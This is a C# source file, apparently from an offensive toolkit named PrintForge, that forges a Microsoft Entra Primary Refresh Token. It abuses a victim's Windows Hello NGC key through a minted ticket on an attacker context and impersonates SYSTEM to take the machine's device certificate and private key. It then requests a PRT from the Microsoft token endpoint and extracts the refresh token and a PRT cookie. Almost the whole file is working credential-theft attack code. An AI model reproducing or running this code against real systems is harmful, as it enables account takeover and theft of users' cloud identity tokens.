using JWT;
using JWT.Algorithms;
using JWT.Builder;
using Newtonsoft.Json;
using OktaTerrify.Signers;
using PrintForge.Support;
using Shwmae;
using System;
using System.Collections.Generic;
using System.Net.Http;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;

namespace PrintForge.Attack {

    //  Turns a released SEK (ForgeChain) into an Entra PRT.  The novel part is
    //  the assertion signer: the victim's Azure AD NGC key is exercised via
    //  KeySigner (s_NgcIsoSignHash on the attacker ctx, gated on the minted
    //  ticket).  Everything downstream is the standard Shwmae/roadtx flow.
    internal sealed class EntraPrtForge {

        readonly KeySigner _signer;
        readonly Guid _victimContainer;

        public string Prt { get; private set; }
        public string RefreshToken { get; private set; }
        public string PrtCookie { get; private set; }
        public NgcKeyInfo Key { get; private set; }

        public EntraPrtForge(RPC.INgcIsoOps ngc, IntPtr attackerCtx,
                             long ticketCache, long ticketTx, Guid victimContainer, NgcKeyInfo entraKey) {
            _signer = new KeySigner(ngc, attackerCtx, ticketCache, ticketTx, victimContainer);
            _victimContainer = victimContainer;
            Key = entraKey;
        }

        static void Say(string t, string s) => Console.WriteLine($"[*] {"PRT",-5} {t,-34} : {s}");

        public void Run() {

            Say("Entra key", $"{Key.Email}  kid={Key.AzureKid?.Substring(0, 8)}..");

            // 2 — device cert + key (machine-scoped; access under SYSTEM)
            X509Certificate2 deviceCert;
            RSACng deviceKey;
            using (Impersonation.As("SYSTEM")) {
                deviceCert = Shwmae.Ngc.Original.Keys.AzureADKey.FindDeviceCert()
                    ?? throw new InvalidOperationException("No Entra device cert (CloudDomainJoin) found — is this machine Entra-joined?");
                deviceKey = deviceCert.GetRSAPrivateKey() as RSACng
                    ?? throw new InvalidOperationException("Device cert has no RSACng private key.");
            }
            Say("Device cert", deviceCert.Thumbprint);

            // 3 — build the vtl0 TPM blob for the victim's key
            var vtl0Blob = _signer.BuildVtl0Blob(Key);
            Say("vtl0 TPM blob", $"{vtl0Blob.Length} B");

            // 4 — srv_challenge nonce
            var http = new HttpClient();
            var nonce = Utils.GetChallenge(Key.TenantId);
            Say("srv_challenge nonce", nonce);

            // 5 — sign the assertion with the victim's key via the minted ticket
            var assertion = BuildAssertionJwt(nonce, vtl0Blob);
            Say("Assertion JWT (victim key)", $"{assertion.Length} B  <== SIGNED VIA MINTED TICKET");

            // 6 — wrap in the device-key-signed PRT request (device key: SYSTEM)
            string requestJwt;
            using (Impersonation.As("SYSTEM"))
                requestJwt = BuildPrtRequestJwt(nonce, assertion, deviceKey, deviceCert);

            // 7 — request the PRT
            var tokenUrl = $"https://login.microsoftonline.com/{Key.TenantId}/oauth2/token";
            var resp = http.PostAsync(tokenUrl, new FormUrlEncodedContent(new[] {
                    new KeyValuePair<string,string>("request", requestJwt),
                    new KeyValuePair<string,string>("windows_api_version", "2.2"),
                    new KeyValuePair<string,string>("grant_type", "urn:ietf:params:oauth:grant-type:jwt-bearer"),
                    new KeyValuePair<string,string>("tgt", "true"),
                })).Result.Content.ReadAsStringAsync().Result;

            ParsePrt(resp);
        }

        //  IJwtAlgorithm that signs the assertion via KeySigner.
        sealed class TrustletRs256 : IJwtAlgorithm {
            readonly KeySigner _s; readonly NgcKeyInfo _k; readonly byte[] _vtl0;
            public TrustletRs256(KeySigner s, NgcKeyInfo k, byte[] vtl0) { _s = s; _k = k; _vtl0 = vtl0; }
            public string Name => "RS256";
            public HashAlgorithmName HashAlgorithmName => HashAlgorithmName.SHA256;
            public byte[] Sign(byte[] key, byte[] bytesToSign) => _s.SignData(_k, bytesToSign, _vtl0);
        }

        string BuildAssertionJwt(string nonce, byte[] vtl0Blob) {
            var issued = DateTime.UtcNow;
            return JwtBuilder.Create()
                .AddHeader("kid", Key.AzureKid)
                .AddHeader("typ", "JWT")
                .AddHeader("use", "ngc")
                .Audience(Key.TenantId.ToUpper())
                .Issuer(Key.Email)
                .IssuedAt(issued)
                .ExpirationTime(issued.AddMinutes(5))
                .AddClaim("request_nonce", nonce)
                .AddClaim("scope", "openid aza ugs")
                .WithAlgorithm(new TrustletRs256(_signer, Key, vtl0Blob))
                .WithDateTimeProvider(new UtcDateTimeProvider())
                .WithSecret(new byte[0])
                .Encode();
        }

        string BuildPrtRequestJwt(string nonce, string assertion, RSACng deviceKey, X509Certificate2 deviceCert) {
            return JwtBuilder.Create()
                .AddHeader("kid", Key.AzureKid)
                .AddHeader("typ", "JWT")
                .AddHeader("x5c", Convert.ToBase64String(deviceCert.Export(X509ContentType.Cert)))
                .AddClaim("request_nonce", nonce)
                .AddClaim("scope", "openid aza ugs")
                .AddClaim("win_ver", "10.0.22621.2792")
                .AddClaim("grant_type", "urn:ietf:params:oauth:grant-type:jwt-bearer")
                .AddClaim("username", Key.Email)
                .AddClaim("assertion", assertion)
                .AddClaim("group_sids", new string[] { })
                .AddClaim("client_id", "38aa3b87-a06d-4817-b275-7a316988d93b")
                .WithAlgorithm(new CngRSAAlgorithm(deviceKey))
                .WithDateTimeProvider(new UtcDateTimeProvider())
                .WithSecret(new byte[0])
                .Encode();
        }

        void ParsePrt(string response) {
            Prt = response;
            dynamic prt;
            try { prt = JsonConvert.DeserializeObject<dynamic>(response); }
            catch { throw new InvalidOperationException("Token endpoint did not return JSON: " + response); }

            if (prt == null || prt["refresh_token"] == null)
                throw new InvalidOperationException("PRT response has no refresh_token: " + response);

            RefreshToken = prt["refresh_token"];
            try { PrtCookie = Utils.GeneratePRTCookie(prt, Key.TenantId); } catch { /* best-effort */ }
        }
    }
}
